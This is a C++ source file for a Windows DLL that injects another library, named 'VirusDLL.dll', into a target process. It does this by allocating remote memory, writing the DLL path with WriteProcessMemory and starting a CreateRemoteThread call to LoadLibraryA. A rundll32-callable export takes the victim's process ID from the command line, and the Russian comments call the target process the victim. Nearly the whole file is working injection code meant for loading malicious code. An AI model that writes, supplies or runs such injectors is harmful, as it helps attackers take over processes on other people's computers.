
#include <Windows.h>
#include <winerror.h>

void DllInjector(DWORD dwProcessID)
{
    char szDLLPathToInject[] = { "VirusDLL.dll" }; // Путь к внедряемой DLL
    int nDLLPathLen = lstrlenA(szDLLPathToInject); // Размер строки
    int nTotBytesToAllocate = nDLLPathLen + 1; // including NULL character.

    // 0. Open The process (Открываем целевой процесс с правами на создание потоков и запись в память.)
    HANDLE hProcess = OpenProcess(PROCESS_CREATE_THREAD | PROCESS_VM_WRITE | PROCESS_VM_OPERATION, FALSE, dwProcessID);

    // 1. Alocate heap memory in remote process (Выделяем память в адресном пространстве жертвы под путь к DLL.)
    LPVOID lpHeapBaseAddress1 = VirtualAllocEx(hProcess, NULL, nTotBytesToAllocate, MEM_COMMIT, PAGE_READWRITE);

    // 2. Write the DLL path in the remote alocated heap memory. (Записываем путь к DLL в выделенную память.)
    SIZE_T lNumberOfBytesWritten = 0;
    WriteProcessMemory(hProcess, lpHeapBaseAddress1, szDLLPathToInject, nTotBytesToAllocate, &lNumberOfBytesWritten);

    // 3.0. Get the starting address of the function LoadLibrary which is available in kernal32.dll (Получаем адрес LoadLibraryA из kernel32.dll)
    LPTHREAD_START_ROUTINE lpLoadLibraryStartAddress = (LPTHREAD_START_ROUTINE)GetProcAddress(GetModuleHandle(L"Kernel32.dll"), "LoadLibraryA");

    // 3.1. Call LoadLibraryin remote process and pass the remote heap memory which contains the dll path to load. (Удаленно вызываем загрузку библиотеки)
    CreateRemoteThread(hProcess, NULL, 0, lpLoadLibraryStartAddress, lpHeapBaseAddress1, 0, NULL);

    CloseHandle(hProcess);
}

// Экспортируемая функция для вызова через Rundll32.
extern "C"
{
    __declspec(dllexport) void WINAPI HelperFunc(HWND hwnd, HINSTANCE hinst, LPSTR lpszCmdLine, int nCmdShow)
    {
        DllInjector(atoi(lpszCmdLine));
    }
}

BOOL WINAPI DllMain(
    HINSTANCE hinstDLL,  // handle to DLL module
    DWORD fdwReason,     // reason for calling function
    LPVOID lpvReserved)  // reserved
{
    // Perform actions based on the reason for calling.
    switch (fdwReason)
    {
    case DLL_PROCESS_ATTACH:
        // Initialize once for each new process.
        // Return FALSE to fail DLL load.
        break;

    case DLL_THREAD_ATTACH:
        // Do thread-specific initialization.
        break;

    case DLL_THREAD_DETACH:
        // Do thread-specific cleanup.
        break;

    case DLL_PROCESS_DETACH:

        if (lpvReserved != nullptr)
        {
            break; // do not do cleanup if process termination scenario
        }

        // Perform any necessary cleanup.
        break;
    }
    return TRUE;  // Successful DLL_PROCESS_ATTACH.
}
